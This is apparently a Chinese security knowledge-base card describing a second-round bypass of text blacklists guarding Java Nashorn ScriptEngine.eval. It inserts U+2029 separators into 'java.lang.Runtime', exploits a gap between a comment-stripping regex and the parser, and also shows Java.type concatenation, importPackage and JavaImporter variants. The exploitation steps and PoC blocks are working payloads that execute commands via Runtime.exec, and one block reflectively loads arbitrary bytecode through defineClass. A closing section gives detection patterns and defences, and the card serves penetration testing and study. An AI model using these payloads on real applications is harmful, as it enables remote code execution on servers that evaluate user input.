---
id: web-java-rce-nashorn-blacklist-round2-unicode-comment-parser-differential
title: Nashorn 脚本引擎黑名单第二轮绕过：Unicode 行分隔符与注释过滤正则的解析差异
type: scenario
domain: web
path: web/java/rce
technique: nashorn-text-blacklist-unicode-comment-parser-differential-bypass
tags:
- java
- nashorn
- scriptengine
- blacklist-bypass
- parser-differential
- unicode
- comment-bypass
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V958
  verified_at: '2026-11-18T06:36:47+08:00'
  notes: 已对照原文全文核对（本篇无图片）：Nashorn 全局 Packages/java/javax 别名、Java.type、load(nashorn:mozilla_compat.js)/importPackage/JavaImporter、扩展黑名单含 invoke/newinstance、SecureClassLoader 反射 defineClass 链及其被封边界均与原文一致；Lexer 空白/行终止符字符集与 skipComments 源码、注释剥除正则 (?://.*) 与 Java 字符串 '//'+换行+'Runtime' 的解析差异、U+2029 切断 java.lang.Runtime 的机制均与原文一致；原文 test53 纯 unicode 转义被检出、# 注释未成功等未写入技法与 skipped 处理一致。修正：JDK 版本表述由'JDK 8–15'改为'JDK 8–14，JDK 15 起移除 Nashorn'（JEP 372，原文'JDK8-JDK15适用'与'JDK15移除'自相矛盾）。dedup：与同系列 Java.type 篇及 JEP202 ClassFilter 卡为不同机制，非同链。原文无受影响版本，未设 affected_versions。未复跑 env。
url: /docs/web/java/rce/web-java-rce-nashorn-blacklist-round2-unicode-comment-parser-differential/
draft: false
kb_aliases:
- Nashorn 黑名单绕过2
- java中js命令执行的攻与防2
- U+2028 Nashorn
- 注释正则绕过黑名单
- java.lang.// 换行 Runtime
- ScriptEngine eval 黑名单绕过
---

## 一句话结论

应用把用户输入交给 Nashorn（JDK 8–14 的 `ScriptEngineManager().getEngineByName("js")`，JDK 15 起移除 Nashorn）前只用文本黑名单/正则过滤时，可在类名或属性链中插入 Nashorn 词法器认可的 Unicode 空白/行分隔符（如 U+2028/U+2029），或利用注释剥除正则 `(?://.*)` 与解析器的不一致（`java.lang.//` 后换行再接 `Runtime`），使黑名单匹配不到连续的 `java.lang.Runtime` 等关键字，而 Nashorn 仍将其解析为同一成员访问并执行命令。

## 原理

- **攻击面**：Nashorn 为脚本暴露 `Packages`/`java`/`javax` 等全局对象、`Java.type`、`load("nashorn:mozilla_compat.js")` 兼容层、`JavaImporter` 等 Java 互操作能力；防御方通常在 `eval` 前对输入做 `contains` 黑名单和注释/正则清洗，但脚本引擎是图灵完备的，文本过滤与真正解析器之间存在语义差。
- **Nashorn Lexer 的空白字符集**：`jdk.nashorn.internal.parser.Lexer` 把 LF/CR、U+2028（line separator）、U+2029（paragraph separator）、U+000B、U+000C、U+00A0、U+1680、U+180E、U+2000–U+200A、U+202F、U+205F、U+3000、U+FEFF 等都视作 JS 空白或行终止符。这些字符出现在 token 之间（包括 `.` 与标识符之间）是合法的，解析时被忽略，语义不变。
- **黑名单失配**：黑名单按连续字符串匹配（如 `contains("java.lang.Runtime")`）。在 `java.` 与 `lang` 之间插入 U+2028 后，过滤器看到的字符串不再包含连续关键字，匹配失败；Nashorn 词法分析把该字符当空白/行终止符跳过，最终 AST 仍是 `java.lang.Runtime`——文本层与解析层的差异造成绕过。原文实测 U+2029 有效；并非所有 Unicode 空白都能穿过（部分被过滤链规范化或处理顺序影响），需要逐个测试。
- **注释剥除正则的差异**：清洗代码用 `(?://.*)` 把 `//` 到行尾替换为空格，但它只处理到行尾且不处理解析器语义。输入 `java.lang.//` + 换行 + `Runtime.getRuntime()...` 时，正则把 `//` 之后到行尾内容替换掉，得到 `java.lang. ` + 换行 + `Runtime...`；黑名单看不到连续的 `java.lang.Runtime`，而 Nashorn 允许 `.` 与属性名之间存在空白/换行，仍解析为 `java.lang.Runtime`。
- **同轮的其他引擎特性**：`Java.type("java.lang" + ".Runtime")` 用字符串拼接规避关键字匹配；`load("nashorn:mozilla_compat.js")` 后 `importPackage(java.lang); Runtime.getRuntime()`；`JavaImporter(java.lang)` + `with` 作用域直接引用 `Runtime`。这些依赖黑名单未覆盖相应特性。
- **反射链变体**：黑名单封禁 `java.lang.Class`/`java.lang.ClassLoader` 但未禁 `invoke`/`newinstance` 时，可用未被封禁的子类 `java.security.SecureClassLoader.class` 取 `getSuperclass()` 得到 `ClassLoader` 的 Class 对象，`getDeclaredMethod("defineClass", byte[].class, int.class, int.class)` + `setAccessible(true)` 后 `invoke` 加载 Base64 字节码并实例化；该链在防御方进一步把 `invoke`/`newinstance` 加入黑名单后失效（原文以此说明黑名单只能不断打补丁）。

## 触发条件

- 目标 JVM 含可用 JS 引擎（JDK 8–14 自带 Nashorn，JDK 15 起移除；原文所述 JDK8–15 中 15 已无 Nashorn），应用使用 `ScriptEngine.eval` 执行用户可控字符串。
- 防御仅为文本黑名单/正则清洗，未启用 Nashorn `ClassFilter`、禁止 Java 互操作或真正的沙箱。
- 黑名单覆盖了 `Java.type`/`importPackage`/`Runtime` 等常规关键字但未对输入做 Unicode 归一化/解析级校验。
- 进程对命令执行/文件等目标操作有权限。

## 利用步骤

1. 用 `1+1` 确认表达式被 eval；提交含被禁关键字的 payload，观察是拦截还是执行，确认黑名单范围（如 Java.type、importPackage、java.lang.Runtime、invoke 是否被禁）。
2. Unicode 绕过：把类名中的 `.` 后或标识符间插入 U+2028（或逐一尝试 Lexer 空白表中的字符），如 `java.[U+2029]lang.Runtime.getRuntime().exec("calc")`；先用 `java.[U+2029]lang.System.getProperty("java.version")` 一类无害调用验证解析是否还原。
3. 注释绕过：构造 `java.lang.//` + 换行 + `Runtime.getRuntime().exec("calc")`，让注释剥离正则产生不连续字符串，而解析器仍视作成员访问。
4. 若 `Java.type`/兼容层未被封禁，直接用字符串拼接或 `load("nashorn:mozilla_compat.js")` + `importPackage`/`JavaImporter` 执行；若 Class/ClassLoader 被封但反射关键字未封，用 SecureClassLoader 反射 `defineClass` 加载自定义字节码。
5. 执行后清理/验证（`whoami`、弹出计算器或写入临时文件）。

## PoC

```javascript
// Unicode 行分隔符（U+2029）切断 java.lang.Runtime
var x = java.[U+2029]lang.Runtime.getRuntime().exec("calc");
```

```javascript
// 注释剥离正则与解析器差异
var test = mainOutput();
function mainOutput() { var x = java.lang.//
Runtime.getRuntime().exec("calc"); };
```

```javascript
// 同轮其它变体
var JavaTest = Java.type("java.lang" + ".Runtime"); JavaTest.getRuntime().exec("calc");
load("nashorn:mozilla_compat.js"); importPackage(java.lang); Runtime.getRuntime().exec("calc");
var importer = JavaImporter(java.lang); with (importer) { Runtime.getRuntime().exec("calc"); }
```

```javascript
// Class/ClassLoader 被封、invoke/newinstance 未封时的反射 defineClass
var clazz = java.security.SecureClassLoader.class;
var method = clazz.getSuperclass().getDeclaredMethod('defineClass', 'anything'.getBytes().getClass(), java.lang.Integer.TYPE, java.lang.Integer.TYPE);
method.setAccessible(true);
var bytes = java.util.Base64.getDecoder().decode(classBytes);
var constructor = clazz.getDeclaredConstructor();
constructor.setAccessible(true);
var clz = method.invoke(constructor.newInstance(), bytes, 0, bytes.length);
clz.newInstance();
```

## 变体与关联

- 与 [[web-java-rce-nashorn-java-type-blacklist-file-read]] 为同一系列的前后篇：前篇针对仅拦 `import`/`java.lang.Runtime`/`new` 的简单黑名单用 `Java.type` 读文件；本卡针对已扩充黑名单（Java.type、importPackage、importClass、JavaImporter、Class、ClassLoader、Runtime、System、ProcessBuilder、invoke、newinstance 等）后的第二轮绕过。
- 同族思路：字符串拼接类名、`Packages.java.lang.Runtime`、`Class.forName`、`__noSuchProperty__`、二次 `ScriptEngineManager` eval、Rhino 的 `importClass`/`importPackage`。
- 解析差异类思路可推广到其他脚本/表达式引擎（SpEL、OGNL、Groovy）的黑名单：过滤器与解析器对空白、注释、编码的处理不一致。
- 边界：启用 Nashorn `ClassFilter`/禁用 Java 互操作、JDK 15+ 无 Nashorn、输入白名单为纯算术 token 时，本链不成立。

## 检测与防御

- 防御根本：不要对用户输入使用 `eval`/`ScriptEngine`；必须计算表达式时用只接受数字、运算符、括号的算术解析器并限制长度。
- 若必须执行脚本：启用 Nashorn ClassFilter 白名单（禁止 `java.*` 等互操作）、使用 GraalJS 沙箱、独立低权限进程/容器，设置超时与资源限制；升级到无内置 Nashorn 的 JDK。
- 文本清洗的正确姿势：先做 Unicode 归一化（NFKC）并剔除/转义所有 Lexer 空白与行终止符（U+2028/U+2029、U+00A0、U+3000、U+FEFF 等）再做黑名单，但黑名单本身仍是可绕过的补丁式防御，不能替代白名单/沙箱。
- 检测：请求参数中出现 U+2028/U+2029/U+00A0/U+3000 等异常空白、`.//` 换行拼接、`mozilla_compat`、`importPackage`、`JavaImporter`、`Java.type`、`SecureClassLoader`、`defineClass`、`setAccessible`、`getSuperclass` 等组合；脚本引擎内出现非预期的类加载/进程创建/文件访问；对 eval 接口的异常输入做告警。
